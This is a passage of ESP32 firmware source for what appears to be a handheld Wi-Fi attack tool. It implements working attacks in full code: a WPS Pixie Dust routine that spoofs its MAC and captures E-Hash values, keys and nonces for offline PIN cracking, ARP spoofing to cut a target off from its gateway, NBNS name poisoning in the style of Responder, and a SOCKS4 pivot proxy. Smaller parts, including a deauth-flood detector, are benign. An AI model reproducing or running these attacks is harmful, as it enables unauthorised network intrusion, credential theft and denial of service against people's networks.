    p = wps_put_attr(p, WPS_ATTR_MODEL_NAME, (const uint8_t*)model, 7);
    // Dev Name
    static const char dname[] = "Registrar";
    p = wps_put_attr(p, WPS_ATTR_DEV_NAME, (const uint8_t*)dname, 9);

    // Primary Device Type: 00:01:00:50:F2:04:00:01 = Computer
    uint8_t pdt[8] = {0x00,0x01,0x00,0x50,0xF2,0x04,0x00,0x01};
    p = wps_put_attr(p, WPS_ATTR_PRIMARY_DEV_TYPE, pdt, 8);

    // RF Bands: 2.4GHz
    p = wps_put_u8(p, WPS_ATTR_RF_BANDS, 0x01);
    // Assoc State: Not Associated
    p = wps_put_u16(p, WPS_ATTR_ASSOC_STATE, 0x0000);
    // Dev Password ID: PIN
    p = wps_put_u16(p, WPS_ATTR_DEV_PASS_ID, 0x0000);
    // Config Error: No Error
    p = wps_put_u16(p, WPS_ATTR_CONFIG_ERROR, 0x0000);
    // OS Version
    uint8_t osv[4] = {0x80,0x00,0x00,0x00};
    p = wps_put_attr(p, WPS_ATTR_OS_VERSION, osv, 4);

    // Authenticator = HMAC-SHA256(M1 || M2)[0:8]
    // For now leave as zeros — AP may still respond with M3 (Pixie Dust doesn't verify)
    uint8_t auth[8] = {0};
    p = wps_put_attr(p, WPS_ATTR_AUTHENTICATOR, auth, 8);

    return (uint16_t)(p - out);
}

// WPS promiscuous callback — capture EAP/WPS frames
static void wpsCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_wpsActive || !s_wps) return;
    if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;

    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload;
    uint16_t plen    = pkt->rx_ctrl.sig_len;
    if (plen < 32) return;

    // Data frame from AP
    if ((d[0] & 0x0C) != 0x08) return;
    bool fromDS = (d[1] & 0x02) != 0;
    if (!fromDS) return;

    // Check src = AP MAC
    const uint8_t *src = d + 10; // addr2 = BSSID when FromDS
    if (memcmp(src, s_wps->apMac, 6) != 0) return;

    // Find LLC/SNAP + EAPOL
    uint8_t hdrLen = ((d[0]>>4)&0x08) ? 26 : 24;
    if (plen < (uint16_t)(hdrLen + 10)) return;
    const uint8_t *llc = d + hdrLen;
    if (llc[6] != 0x88 || llc[7] != 0x8E) return;

    const uint8_t *eapol = llc + 8;
    uint16_t erem = plen - hdrLen - 8;
    if (erem < 4) return;

    if (eapol[1] != 0x00) return; // EAP packet type
    const uint8_t *eap = eapol + 4;
    uint16_t eaplen = erem - 4;
    if (eaplen < 5) return;

    uint8_t eap_code = eap[0]; // 1=Request
    uint8_t eap_id   = eap[1];
    uint8_t eap_type = eap[4];

    if (eap_code == 0x01 && eap_type == 0x01) {
        // EAP-Request/Identity — AP asking for identity
        s_wps->eapId = eap_id;
        LOG_printf(C_CYAN "[wps] Got EAP-Request/Identity, id=%d" C_RESET "\n", eap_id);
        wps_send_eap_identity(s_wps);
        return;
    }

    // EAP-Request with WPS vendor type (0xFE, OUI 00-50-F2-04)
    if (eap_code != 0x01 || eap_type != 0xFE) return;
    if (eaplen < 10) return;
    // Check OUI 00:50:F2:04 vendor type
    if (eap[5]!=0x00 || eap[6]!=0x50 || eap[7]!=0xF2 || eap[8]!=0x04) return;

    s_wps->eapId = eap_id;

    // WSC data starts at eap[9], opcode at eap[9], flags at eap[10]
    uint8_t opcode = eap[9];
    // WSC_MSG = 0x04
    if (opcode != 0x04) return;

    const uint8_t *wsc = eap + 12; // skip opcode(1)+flags(1)+length(2)
    uint16_t wsclen = eaplen - 12;
    if (wsclen < 4) return;

    // Find MSG_TYPE attr
    uint16_t mt_len = 0;
    const uint8_t *mt = wps_find_attr(wsc, wsclen, WPS_ATTR_MSG_TYPE, &mt_len);
    if (!mt || mt_len < 1) return;
    uint8_t msgType = mt[0];

    if (msgType == WPS_MSG_M1) {
        LOG_printf(C_GREEN "[wps] Got M1" C_RESET "\n");
        s_wps->gotM1 = true;

        // Extract Enrollee Nonce
        uint16_t l;
        const uint8_t *v = wps_find_attr(wsc, wsclen, 0x101A, &l); // Enrollee Nonce
        if (v && l==16) memcpy(s_wps->eNonce, v, 16);

        // Extract AP Public Key (PKe)
        v = wps_find_attr(wsc, wsclen, WPS_ATTR_PUBLIC_KEY, &l);
        if (v && l==192) {
            memcpy(s_wps->PKe, v, 192);

            // Compute DH shared secret: (PKe)^x mod p
            uint8_t dhSecret[192];
            wps_dh_compute(s_wps->PKe, &s_wps->X, dhSecret);
            wps_derive_keys(s_wps, dhSecret, 192);
            LOG_printf(C_CYAN "[wps] DH keys derived" C_RESET "\n");
        }

        // Send M2
        uint8_t m2body[512];
        uint16_t m2len = wps_build_m2(s_wps, m2body, sizeof(m2body));

        // Wrap in EAP-Response WSC_MSG
        uint8_t eap_rsp[12 + m2len];
        eap_rsp[0] = 0x02; // Response
        eap_rsp[1] = s_wps->eapId;
        uint16_t total = 12 + m2len;
        eap_rsp[2] = (total>>8)&0xFF; eap_rsp[3] = total&0xFF;
        eap_rsp[4] = 0xFE; // Expanded type
        eap_rsp[5]=0x00; eap_rsp[6]=0x50; eap_rsp[7]=0xF2; eap_rsp[8]=0x04; // OUI
        eap_rsp[9] = 0x04; // WSC_MSG
        eap_rsp[10]= 0x00; // flags
        eap_rsp[11]= 0x00;
        memcpy(eap_rsp+12, m2body, m2len);

        uint8_t epkt[4+total];
        epkt[0]=0x01; epkt[1]=0x00; epkt[2]=(total>>8)&0xFF; epkt[3]=total&0xFF;
        memcpy(epkt+4, eap_rsp, total);

        uint8_t frame[600];
        uint16_t flen = buildEapolFrame(frame, s_wps->ourMac, s_wps->apMac, epkt, 4+total);
        esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
        LOG_printf(C_CYAN "[wps] Sent M2" C_RESET "\n");
    }
    else if (msgType == WPS_MSG_M3) {
        LOG_printf(C_GREEN "[wps] Got M3 — extracting E-Hash1, E-Hash2" C_RESET "\n");
        s_wps->gotM3 = true;

        uint16_t l;
        const uint8_t *v = wps_find_attr(wsc, wsclen, WPS_ATTR_E_HASH1, &l);
        if (v && l==32) memcpy(s_wps->eHash1, v, 32);
        v = wps_find_attr(wsc, wsclen, WPS_ATTR_E_HASH2, &l);
        if (v && l==32) memcpy(s_wps->eHash2, v, 32);

        LOG_printf(C_GREEN "[wps] E-Hash1: ");
        for(int i=0;i<32;i++) LOG_printf("%02x", s_wps->eHash1[i]);
        LOG_printf(C_RESET "\n" C_GREEN "[wps] E-Hash2: ");
        for(int i=0;i<32;i++) LOG_printf("%02x", s_wps->eHash2[i]);
        LOG_printf(C_RESET "\n");

        LOG_printf(C_GREEN C_BRIGHT "[wps] PIXIE DUST DATA CAPTURED!" C_RESET "\n");
        LOG_printf(C_YELLOW "[wps] AP MAC  : %02x:%02x:%02x:%02x:%02x:%02x\n",
            s_wps->apMac[0],s_wps->apMac[1],s_wps->apMac[2],
            s_wps->apMac[3],s_wps->apMac[4],s_wps->apMac[5]);
        LOG_printf("[wps] PKe (AP pub key) first 16B: ");
        for(int i=0;i<16;i++) LOG_printf("%02x", s_wps->PKe[i]);
        LOG_printf("..." C_RESET "\n");
        LOG_printf(C_YELLOW "[wps] AuthKey : ");
        for(int i=0;i<32;i++) LOG_printf("%02x", s_wps->authKey[i]);
        LOG_printf(C_RESET "\n");

        // Send all to S3 for offline PIN brute-force
        uint8_t pbuf[6+32+32+32+32+192+16+16];
        uint8_t pidx = 0;
        memcpy(pbuf+pidx, s_wps->apMac,   6); pidx+=6;
        memcpy(pbuf+pidx, s_wps->eHash1,  32); pidx+=32;
        memcpy(pbuf+pidx, s_wps->eHash2,  32); pidx+=32;
        memcpy(pbuf+pidx, s_wps->authKey, 32); pidx+=32;
        memcpy(pbuf+pidx, s_wps->PKe,     192); pidx+=192; // truncate for frame limit
        // Note: PKe is 192B, may exceed C5_MAX_PAYLOAD=255 — send first 128B
        // Reset and send smaller payload
        pidx = 0;
        memcpy(pbuf+pidx, s_wps->apMac,  6); pidx+=6;
        memcpy(pbuf+pidx, s_wps->eHash1, 32); pidx+=32;
        memcpy(pbuf+pidx, s_wps->eHash2, 32); pidx+=32;
        memcpy(pbuf+pidx, s_wps->authKey,32); pidx+=32;
        memcpy(pbuf+pidx, s_wps->eNonce, 16); pidx+=16;
        memcpy(pbuf+pidx, s_wps->rNonce, 16); pidx+=16;
        sendFrame(C5_RSP_WPS_PIXIE, pbuf, pidx);

        s_wpsStop = true; // Got what we need
    }
}

static void wpsTaskFn(void *arg) {
    if (!s_wps) { vTaskDelete(nullptr); return; }

    // Generate random Registrar Nonce
    mbedtls_entropy_init(&s_wps->entropy);
    mbedtls_ctr_drbg_init(&s_wps->drbg);
    mbedtls_ctr_drbg_seed(&s_wps->drbg, mbedtls_entropy_func, &s_wps->entropy,
                          (const unsigned char*)"wps", 3);

    // Generate DH key pair using mbedtls_mpi
    mbedtls_mpi_init(&s_wps->X);
    mbedtls_mpi_init(&s_wps->GX);

    // Generate random 192-byte private key x
    uint8_t xbytes[192];
    mbedtls_ctr_drbg_random(&s_wps->drbg, xbytes, 192);
    xbytes[0] &= 0x7F; // ensure positive
    mbedtls_mpi_read_binary(&s_wps->X, xbytes, 192);

    // PKr = g^x mod p  (g=2)
    uint8_t g192[192] = {0}; g192[191] = 0x02;
    wps_dh_compute(g192, &s_wps->X, s_wps->PKr);

    mbedtls_ctr_drbg_random(&s_wps->drbg, s_wps->rNonce, 16);

    // Setup WiFi
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(100);
    if (s_wps->apChannel <= 14) esp_wifi_set_band(WIFI_BAND_2G);
    else                         esp_wifi_set_band(WIFI_BAND_5G);
    esp_wifi_set_channel(s_wps->apChannel, WIFI_SECOND_CHAN_NONE);
    delay(50);

    // Save original MAC before spoofing
    uint8_t realMac[6];
    esp_wifi_get_mac(WIFI_IF_STA, realMac);

    // Use random locally-administered MAC
    mbedtls_ctr_drbg_random(&s_wps->drbg, s_wps->ourMac, 6);
    s_wps->ourMac[0] = (s_wps->ourMac[0] & 0xFE) | 0x02;
    esp_wifi_set_mac(WIFI_IF_STA, s_wps->ourMac);

    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA
                                                 | WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(wpsCb);
    esp_wifi_set_promiscuous(true);

    s_wpsActive = true;
    LOG_printf(C_CYAN "[wps] started on ch=%d, AP=%02x:%02x:%02x:%02x:%02x:%02x" C_RESET "\n",
        s_wps->apChannel,
        s_wps->apMac[0],s_wps->apMac[1],s_wps->apMac[2],
        s_wps->apMac[3],s_wps->apMac[4],s_wps->apMac[5]);
    LOG_printf(C_CYAN "[wps] Our MAC: %02x:%02x:%02x:%02x:%02x:%02x" C_RESET "\n",
        s_wps->ourMac[0],s_wps->ourMac[1],s_wps->ourMac[2],
        s_wps->ourMac[3],s_wps->ourMac[4],s_wps->ourMac[5]);

    // Send EAPOL-Start and retry every 3s until M3 received or timeout
    unsigned long end = millis() + 60000; // 60s timeout
    unsigned long lastStart = 0;

    while (!s_wpsStop && millis() < end) {
        if (millis() - lastStart > 3000) {
            wps_send_eapol_start(s_wps);
            lastStart = millis();
        }
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    s_wpsActive = false;
    esp_wifi_set_promiscuous(false);

    // Restore real MAC
    esp_wifi_set_mac(WIFI_IF_STA, realMac);

    mbedtls_mpi_free(&s_wps->X);
    mbedtls_mpi_free(&s_wps->GX);
    mbedtls_ctr_drbg_free(&s_wps->drbg);
    mbedtls_entropy_free(&s_wps->entropy);

    if (!s_wps->gotM3)
        LOG_printf(C_RED "[wps] timeout — no M3 received (AP may not support WPS or PIN disabled)" C_RESET "\n");
    else
        LOG_printf(C_GREEN "[wps] complete" C_RESET "\n");

    vPortFree(s_wps);
    s_wps = nullptr;
    s_wpsTask = nullptr;
    vTaskDelete(nullptr);
}

static void handleWpsPixieStart(const uint8_t *p, uint8_t plen) {
    if (plen < 7) { sendNack(C5_ERR_INVALID_FRAME); return; }
    if (s_wpsTask) {
        s_wpsStop = true;
        unsigned long t = millis();
        while (s_wpsTask && millis()-t < 2000) delay(10);
    }

    s_wps = (WpsPixieData*)pvPortMalloc(sizeof(WpsPixieData));
    if (!s_wps) { sendNack(C5_ERR_BUSY); return; }
    memset(s_wps, 0, sizeof(WpsPixieData));

    memcpy(s_wps->apMac, p, 6);
    s_wps->apChannel = p[6];
    s_wpsStop = false;

    if (!taskCreate(wpsTaskFn, "wps", 16384, nullptr, 4, &s_wpsTask)) return;
    taskRegAdd("wps", &s_wpsTask, &s_wpsStop, RES_PROMISCUOUS | RES_TX_INJECT);
    sendAck();
}

static void handleWpsPixieStop() {
    s_wpsStop = true;
    unsigned long t = millis();
    while (s_wpsTask && millis()-t < 2000) delay(10);
    sendAck();
}

// =====================================================================
// NetCut - fix f, g: use esp_wifi_80211_tx with 802.11 ARP frame
// =====================================================================
static uint8_t _ncTarget[4], _ncGw[4];
static volatile bool _ncStop = false;

// Build 802.11 Data frame carrying ARP reply
// Total ~60 bytes: 24B 802.11 hdr + 8B LLC/SNAP + 28B ARP
static uint16_t buildArpFrame(uint8_t *out, const uint8_t *ourMac,
                               const uint8_t *targetMac, const uint8_t *targetIP,
                               const uint8_t *spoofIP) {
    // 802.11 Data header
    out[0]=0x08; out[1]=0x02; // Data, To DS
    out[2]=0x3A; out[3]=0x01; // duration
    memcpy(out+4,  targetMac, 6); // RA = target
    memcpy(out+10, ourMac,    6); // TA = us
    memcpy(out+16, ourMac,    6); // DA = target (BSSID for infrastructure)
    out[22]=0x00; out[23]=0x00;   // seq
    // LLC/SNAP
    uint8_t *llc = out + 24;
    llc[0]=0xAA; llc[1]=0xAA; llc[2]=0x03;
    llc[3]=0x00; llc[4]=0x00; llc[5]=0x00;
    llc[6]=0x08; llc[7]=0x06; // EtherType ARP
    // ARP reply
    uint8_t *arp = out + 32;
    arp[0]=0x00; arp[1]=0x01; // HW ethernet
    arp[2]=0x08; arp[3]=0x00; // Proto IPv4
    arp[4]=6; arp[5]=4;       // hw=6, proto=4
    arp[6]=0x00; arp[7]=0x02; // reply
    memcpy(arp+8,  ourMac,  6); // sender MAC = us (spoof)
    memcpy(arp+14, spoofIP, 4); // sender IP = gateway IP (spoof)
    memcpy(arp+18, targetMac,6);// target MAC
    memcpy(arp+24, targetIP, 4);// target IP
    return 60;
}

static void netcutTaskFn(void *) {
    uint8_t ourMac[6];
    esp_wifi_get_mac(WIFI_IF_STA, ourMac);
    uint8_t broadcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    uint8_t frame[60];
    while (!_ncStop) {
        uint16_t flen = buildArpFrame(frame, ourMac, broadcast, _ncTarget, _ncGw);
        esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
        delay(1000);
    }
    netcutTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void handleNetcutStart(const uint8_t *p, uint8_t plen) {
    if (plen < 8) { sendNack(C5_ERR_INVALID_FRAME); return; }
    memcpy(_ncTarget, p,   4);
    memcpy(_ncGw,     p+4, 4);
    _ncStop = false; netcutActive = true;
    if (!taskCreate(netcutTaskFn, "netcut", 4096, nullptr, 3, &netcutTaskHandle)) return;
    taskRegAdd("netcut", &netcutTaskHandle, &_ncStop, RES_WIFI_CONNECT | RES_TX_INJECT);
    sendAck();
}
static void handleNetcutStop() {
    _ncStop = true; netcutActive = false;
    unsigned long t = millis();
    while (netcutTaskHandle != nullptr && millis()-t < 1500) delay(10);
    sendAck();
}

// =====================================================================
// Responder - fix h: proper NBNS response format
// =====================================================================
static volatile bool _respStop = false;

static void responderTaskFn(void *) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) { vTaskDelete(nullptr); return; }
    int opt = 1; setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in addr = {};
    addr.sin_family = AF_INET; addr.sin_port = htons(137); addr.sin_addr.s_addr = INADDR_ANY;
    bind(sock, (struct sockaddr*)&addr, sizeof(addr));

    uint8_t buf[512];
    while (!_respStop) {
        struct sockaddr_in from = {}; socklen_t fromlen = sizeof(from);
        int n = recvfrom(sock, buf, sizeof(buf), MSG_DONTWAIT, (struct sockaddr*)&from, &fromlen);
        if (n >= 12 && (buf[2] & 0x80) == 0) { // is query
            IPAddress myIP = WiFi.localIP();
            // Build NBNS response: copy header, set QR+AA bits, set answer count=1
            uint8_t rsp[512]; memcpy(rsp, buf, n);
            rsp[2] |= 0x85; // QR=1, AA=1, Opcode=0
            rsp[3] = 0x00;
            rsp[6] = 0; rsp[7] = 1; // answer count = 1
            rsp[8] = 0; rsp[9] = 0; // authority = 0
            rsp[10]= 0; rsp[11]= 0; // additional = 0
            // Copy question section then add answer RR
            int qEnd = 12;
            // Skip question name (34 bytes for NBNS encoded name) + type(2) + class(2)
            if (n >= 12 + 34 + 4) qEnd = 12 + 34 + 4;
            int rspLen = qEnd;
            // Answer: name pointer to question name
            rsp[rspLen++] = 0xC0; rsp[rspLen++] = 0x0C;
            // Type NB (0x0020), Class IN (0x0001)
            rsp[rspLen++] = 0x00; rsp[rspLen++] = 0x20;
            rsp[rspLen++] = 0x00; rsp[rspLen++] = 0x01;
            // TTL = 300s
            rsp[rspLen++] = 0x00; rsp[rspLen++] = 0x00;
            rsp[rspLen++] = 0x01; rsp[rspLen++] = 0x2C;
            // RDLENGTH = 6
            rsp[rspLen++] = 0x00; rsp[rspLen++] = 0x06;
            // NB_FLAGS (B node) + IP
            rsp[rspLen++] = 0x00; rsp[rspLen++] = 0x00;
            rsp[rspLen++] = myIP[0]; rsp[rspLen++] = myIP[1];
            rsp[rspLen++] = myIP[2]; rsp[rspLen++] = myIP[3];
            sendto(sock, rsp, rspLen, 0, (struct sockaddr*)&from, fromlen);
        }
        delay(5);
    }
    close(sock);
    responderTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void handleResponderStart(const uint8_t *p, uint8_t plen) {
    _respStop = false; responderActive = true;
    if (!taskCreate(responderTaskFn, "responder", 6144, nullptr, 3, &responderTaskHandle)) return;
    taskRegAdd("responder", &responderTaskHandle, &_respStop, RES_WIFI_CONNECT);
    sendAck();
}
static void handleResponderStop() {
    _respStop = true; responderActive = false;
    unsigned long t = millis();
    while (responderTaskHandle != nullptr && millis()-t < 1000) delay(10);
    sendAck();
}

// =====================================================================
// SOCKS4 proxy
// =====================================================================
static volatile bool _socksStop = false;
static uint16_t _socksPort = 1080;

static void socksClientTask(void *arg) {
    int client = (int)(uintptr_t)arg;
    uint8_t buf[512];
    int n = recv(client, buf, 8, 0);
    if (n < 8 || buf[0] != 0x04 || buf[1] != 0x01) { close(client); vTaskDelete(nullptr); return; }
    uint16_t port = ((uint16_t)buf[2]<<8)|buf[3];
    char ip[16]; snprintf(ip, sizeof(ip), "%d.%d.%d.%d", buf[4],buf[5],buf[6],buf[7]);
    while (recv(client, buf, 1, 0) == 1 && buf[0] != 0); // drain username
    int target = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in ta = {}; ta.sin_family=AF_INET; ta.sin_port=htons(port);
    inet_pton(AF_INET, ip, &ta.sin_addr);
    if (connect(target, (struct sockaddr*)&ta, sizeof(ta)) < 0) {
        uint8_t rsp[8]={0,0x5B,0,0,0,0,0,0}; send(client,rsp,8,0);
        close(client); close(target); vTaskDelete(nullptr); return;
    }
    uint8_t rsp[8]={0,0x5A,0,0,0,0,0,0}; send(client,rsp,8,0);
    int maxfd = client > target ? client : target;
    while (true) {
        fd_set fds; FD_ZERO(&fds); FD_SET(client,&fds); FD_SET(target,&fds);
        struct timeval tv={1,0};
        if (select(maxfd+1,&fds,nullptr,nullptr,&tv)<=0) break;
        if (FD_ISSET(client,&fds)){int r=recv(client,buf,sizeof(buf),0);if(r<=0)break;send(target,buf,r,0);}
        if (FD_ISSET(target,&fds)){int r=recv(target,buf,sizeof(buf),0);if(r<=0)break;send(client,buf,r,0);}
    }
    close(client); close(target); vTaskDelete(nullptr);
}

static void socksServerTask(void *) {
    int srv = socket(AF_INET, SOCK_STREAM, 0);
    int opt=1; setsockopt(srv,SOL_SOCKET,SO_REUSEADDR,&opt,sizeof(opt));
    struct sockaddr_in addr={}; addr.sin_family=AF_INET; addr.sin_port=htons(_socksPort); addr.sin_addr.s_addr=INADDR_ANY;
    bind(srv,(struct sockaddr*)&addr,sizeof(addr)); listen(srv,5);
    while (!_socksStop) {
        struct sockaddr_in ca; socklen_t cl=sizeof(ca);
        fd_set fds; FD_ZERO(&fds); FD_SET(srv,&fds);
        struct timeval tv={1,0};
        if (select(srv+1,&fds,nullptr,nullptr,&tv)>0) {
            int client=accept(srv,(struct sockaddr*)&ca,&cl);
            if (client>=0) xTaskCreate(socksClientTask,"sc",4096,(void*)(uintptr_t)client,3,nullptr);
        }
    }
    close(srv);
    socksTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void handleSocksStart(const uint8_t *p, uint8_t plen) {
    _socksPort = plen>=2 ? ((uint16_t)p[0]<<8)|p[1] : 1080;
    _socksStop = false; socksActive = true;
    if (!taskCreate(socksServerTask, "socks", 8192, nullptr, 3, &socksTaskHandle)) return;
    taskRegAdd("socks", &socksTaskHandle, &_socksStop, RES_WIFI_CONNECT);
    sendAck();
}
static void handleSocksStop() {
    _socksStop = true; socksActive = false;
    unsigned long t=millis();
    while (socksTaskHandle!=nullptr && millis()-t<2000) delay(10);
    sendAck();
}

// =====================================================================
// WiFi handlers
// =====================================================================
static void handleWifiScan(const uint8_t *p, uint8_t plen) {
    uint8_t band = plen>0?p[0]:2;
    // Ensure promiscuous is off and WiFi is in STA mode before scanning
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(100);
    int n=WiFi.scanNetworks(false,true,false,300,0,nullptr,nullptr); // show hidden too
    if (n<=0){sendNack(C5_ERR_NO_AP);return;}
    uint8_t buf[C5_MAX_PAYLOAD]; uint16_t idx=1; uint8_t count=0;
    for(int i=0;i<n&&idx<C5_MAX_PAYLOAD-20;i++){
        String ssid=WiFi.SSID(i);
        uint8_t slen=ssid.length(),apBand=(WiFi.channel(i)>14)?1:0;
        if(band==0&&apBand!=0)continue; if(band==1&&apBand!=1)continue;
        if(idx+slen+12>=C5_MAX_PAYLOAD)break;
        // BSSID (6 bytes) first
        uint8_t *bssid = WiFi.BSSID(i);
        if(bssid) memcpy(buf+idx, bssid, 6); else memset(buf+idx,0,6);
        idx+=6;
        buf[idx++]=slen; memcpy(buf+idx,ssid.c_str(),slen); idx+=slen;
        buf[idx++]=(uint8_t)WiFi.RSSI(i); buf[idx++]=(uint8_t)WiFi.channel(i);
        buf[idx++]=apBand; buf[idx++]=(WiFi.encryptionType(i)!=WIFI_AUTH_OPEN)?1:0;
        count++;
    }
    WiFi.scanDelete();
    buf[0] = count;
    sendFrame(C5_RSP_SCAN_RESULT, buf, idx);
}

static void handleWifiConnect(const uint8_t *p, uint8_t plen) {
    // Protocol: [bssid 6B][channel 1B][ssid_len 1B][ssid up to 32B][pass_len 1B][pass up to 64B]
    // bssid all-zero = connect by SSID only (no BSSID lock)
    // channel 0 = auto-detect via quick scan
    if (plen < 8) { sendNack(C5_ERR_INVALID_FRAME); return; }

    uint8_t bssid[6];
    memcpy(bssid, p, 6);
    uint8_t channel = p[6];
    uint8_t sl = p[7]; if (sl > 32) sl = 32;
    if (plen < (uint16_t)(8 + sl + 1)) { sendNack(C5_ERR_INVALID_FRAME); return; }

    String ssid = String((char*)(p + 8)).substring(0, sl);
    uint8_t pl = p[8 + sl]; String pass = "";
    if (pl > 0 && pl <= 64 && plen >= (uint16_t)(9 + sl + pl))
        pass = String((char*)(p + 9 + sl)).substring(0, pl);

    bool hasBssid = (bssid[0]|bssid[1]|bssid[2]|bssid[3]|bssid[4]|bssid[5]) != 0;

    esp_wifi_set_promiscuous(false);
    deauthStop = true; delay(50);
    WiFi.softAPdisconnect(true);
    WiFi.disconnect(true);
    delay(300);
    WiFi.mode(WIFI_STA); delay(100);

    // Determine band
    uint8_t apChannel = channel;
    if (apChannel == 0 && hasBssid) {
        // Quick scan to find channel for this BSSID
        int n = WiFi.scanNetworks(false, true, false, 200);
        for (int i = 0; i < n; i++) {
            uint8_t *b = WiFi.BSSID(i);
            if (b && memcmp(b, bssid, 6) == 0) { apChannel = WiFi.channel(i); break; }
        }
        WiFi.scanDelete();
    } else if (apChannel == 0) {
        // Find by SSID
        int n = WiFi.scanNetworks(false, true, false, 200);
        for (int i = 0; i < n; i++) {
            if (WiFi.SSID(i) == ssid) { apChannel = WiFi.channel(i); break; }
        }
        WiFi.scanDelete();
    }

    if (apChannel > 14) esp_wifi_set_band(WIFI_BAND_5G);
    else                esp_wifi_set_band(WIFI_BAND_2G);
    delay(50);

    if (hasBssid) {
        // Connect by BSSID — locks to specific AP, ignores roaming
        uint8_t ch = apChannel > 0 ? apChannel : 0;
        LOG_printf(C_BLUE "[wifi] connect BSSID=%02X:%02X:%02X:%02X:%02X:%02X ch=%d\n",
            bssid[0],bssid[1],bssid[2],bssid[3],bssid[4],bssid[5], ch);
        if (pl > 0) WiFi.begin(ssid.c_str(), pass.c_str(), ch, bssid);
        else        WiFi.begin(ssid.c_str(), nullptr,       ch, bssid);
    } else {
        LOG_printf(C_BLUE "[wifi] connect SSID=%s\n", ssid.c_str());
        if (pl > 0) WiFi.begin(ssid.c_str(), pass.c_str());
        else        WiFi.begin(ssid.c_str());
    }

    unsigned long t = millis();
    while (WiFi.status() != WL_CONNECTED && millis()-t < 20000) {
        delay(100);
        if ((millis()-t) % 2000 < 100)
            LOG_printf(C_BLUE "[wifi] status=%d t=%lus\n", WiFi.status(), (millis()-t)/1000);
    }
    if (WiFi.status() == WL_CONNECTED) {
        wifiConnected = true;
        LOG_printf(C_GREEN "[wifi] OK ip=%s\n", WiFi.localIP().toString().c_str());
        sendAck();
    } else {
        WiFi.disconnect(true);
        sendNack(C5_ERR_AUTH_FAIL);
    }
}

static void handleApStart(const uint8_t *p, uint8_t plen) {
    if(plen<1){sendNack(C5_ERR_INVALID_FRAME);return;}
    uint8_t sl=p[0]; if(sl>32)sl=32;
    String ssid=String((char*)(p+1)).substring(0,sl);
    uint8_t pl=p[1+sl]; String pass="";
    if(pl>0&&pl<=64) pass=String((char*)(p+2+sl)).substring(0,pl);
    uint8_t ch=plen>(uint8_t)(2+sl+pl)?p[2+sl+pl]:1;
    WiFi.softAP(ssid.c_str(),pl>0?pass.c_str():nullptr,ch);
    apActive=true; sendAck();
}

static void handleChannelAnalyzer(const uint8_t *p, uint8_t plen) {
    int n=WiFi.scanNetworks(false,false,false,200);
    uint8_t usage[14]={0};
    for(int i=0;i<n;i++){int ch=WiFi.channel(i)-1;if(ch>=0&&ch<14)usage[ch]++;}
    uint8_t bestCh=1,bestUtil=255;
    for(int i=0;i<13;i++){if(usage[i]<bestUtil){bestUtil=usage[i];bestCh=i+1;}}
    WiFi.scanDelete();
    uint8_t buf[3]={bestCh,bestUtil,0};
    sendFrame(C5_RSP_CHANNEL_INFO,buf,3);
}

// =====================================================================
// Jam Detect
// Detects deauth/disassoc floods and beacon floods on a channel.
// Sends async C5_RSP_JAM_ALERT [channel][level 0-3] when triggered.
// level: 1=low(10-30/s) 2=medium(30-100/s) 3=high(>100/s)
// =====================================================================
static volatile uint32_t s_jamDeauthCnt  = 0;
static volatile uint32_t s_jamBeaconCnt  = 0;
static volatile uint8_t  s_jamChannel    = 1;
static TaskHandle_t      s_jamTaskHandle = nullptr;
static volatile bool     s_jamStop       = false;

static void jamPromiscCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!jamActive || type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    if (pkt->rx_ctrl.sig_len < 2) return;
    uint8_t subtype = (pkt->payload[0] >> 4) & 0x0F;
    if (subtype == 0x0C || subtype == 0x0A) {
        // Deauth (0xC) or Disassoc (0xA)
        s_jamDeauthCnt += 1;
    } else if (subtype == 0x08) {
        // Beacon
        s_jamBeaconCnt += 1;
    }
}

static void jamTaskFn(void *) {
    while (!s_jamStop) {
        // Sample over 1 second
        s_jamDeauthCnt = 0;
        s_jamBeaconCnt = 0;
        delay(1000);

        uint32_t deauths = s_jamDeauthCnt;
        uint32_t beacons = s_jamBeaconCnt;

        // Jam level based on deauth flood
        uint8_t level = 0;
        if      (deauths > 100) level = 3;
        else if (deauths > 30)  level = 2;
        else if (deauths > 10)  level = 1;

        // Beacon flood also suspicious (> 200 beacons/s on one channel = flood)
        if (beacons > 200 && level < 2) level = 2;

        if (level > 0) {
            uint8_t alert[2] = {s_jamChannel, level};
            sendFrame(C5_RSP_JAM_ALERT, alert, 2);
            LOG_printf(C_RED C_BRIGHT "[jam] ch=%d deauths=%lu beacons=%lu level=%d" C_RESET "\n",
                s_jamChannel, (unsigned long)deauths, (unsigned long)beacons, level);
        }
    }
    s_jamTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void handleJamDetectStart(const uint8_t *p, uint8_t plen) {
    s_jamChannel = plen > 0 ? p[0] : 1;

    if (s_jamTaskHandle) {
        s_jamStop = true;
        unsigned long t = millis();
        while (s_jamTaskHandle && millis()-t < 1500) delay(10);
    }

    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(50);

    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(jamPromiscCb);
